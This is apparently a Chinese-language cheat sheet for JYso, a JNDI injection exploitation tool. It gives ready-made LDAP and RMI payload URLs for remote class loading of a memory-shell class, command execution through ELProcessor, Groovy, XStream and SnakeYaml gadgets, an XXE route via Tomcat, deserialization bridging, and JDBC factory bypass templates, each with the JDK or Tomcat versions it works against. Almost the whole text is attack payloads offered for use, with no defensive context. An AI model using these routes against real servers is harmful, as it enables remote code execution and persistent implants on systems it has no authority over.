# JYso JNDI 路由速查

> 规则：wiki 明确说明 Gadget / Payload 不区分大小写。

## 1. 远程类加载

- 适用：目标仍允许远程 codebase/class 加载。
- 背景：Oracle JDK `11.0.1 / 8u191 / 7u201 / 6u211` 及以后默认关闭 LDAP 远程 codebase。
- 示例：
  - `ldap://127.0.0.1:1389/basic/M-LF-shell.class`
  - `rmi://127.0.0.1:1099/basic/M-LF-shell.class`

## 2. 本地工厂 / 本地库利用

### ELProcessor

- 依赖：`javax.el.ELProcessor`
- 版本提示：Tomcat `<= 9.0.62` 可用；9.0.63 后 `forceString` 已移除。
- 示例：
  - `ldap://127.0.0.1:1389/elprocessor/M-LF-shell.class`
  - `rmi://127.0.0.1:1099/elprocessor/M-LF-shell.class`

### Groovy

- 依赖：`groovy.lang.GroovyShell`
- 示例：`ldap://127.0.0.1:1389/groovy/command/calc`

### SnakeYaml

- 依赖：`org.yaml.snakeyaml.Yaml`
- 示例：`ldap://127.0.0.1:1389/snakeyaml/url/base64/<base64-url>`

### XStream

- 依赖：`com.thoughtworks.xstream.XStream`
- 示例：`ldap://127.0.0.1:1389/xstream/command/calc`

### MemoryXXE

- 目标点：Tomcat `org.apache.catalina.users.MemoryUserDatabaseFactory`
- 示例：`ldap://127.0.0.1:1389/memoryxxe/url/base64/<base64-xml-url>`

## 3. 反序列化与桥接

### Deserialization

- 行为：向 `javaSerializedData` 写入 gadget 字节流。
- 搭配：与 `-y` 模式生成的 gadget、或 `jyso-payload-crafting` 里的参数前缀一起使用。

### ldap2rmi

- 行为：通过 `javaRemoteLocation` 触发 `decodeRmiObject`，把 LDAP 请求桥接到 RMI factory。
- 示例：`ldap://127.0.0.1:1389/ldap2rmi/<rmi-args>`

## 4. JDBC Bypass

### jdbc1

- 限制：JDK `< 20`
- 可选 `factoryType`：
  - `org.apache.tomcat.dbcp.dbcp2.BasicDataSourceFactory`
  - `org.apache.tomcat.dbcp.dbcp.BasicDataSourceFactory`
  - `org.apache.commons.dbcp2.BasicDataSourceFactory`
  - `org.apache.commons.dbcp.BasicDataSourceFactory`
  - `com.alibaba.druid.pool.DruidDataSourceFactory`
  - `org.apache.tomcat.jdbc.pool.DataSourceFactory`
- 模板：`ldap://<host>:1389/jdbc1/<driver>/<factory>/base64/<jdbc-url-b64>`

### jdbc2

- wiki 未给出展开说明；遇到该路线时，优先回源码核对当前控制器实现。
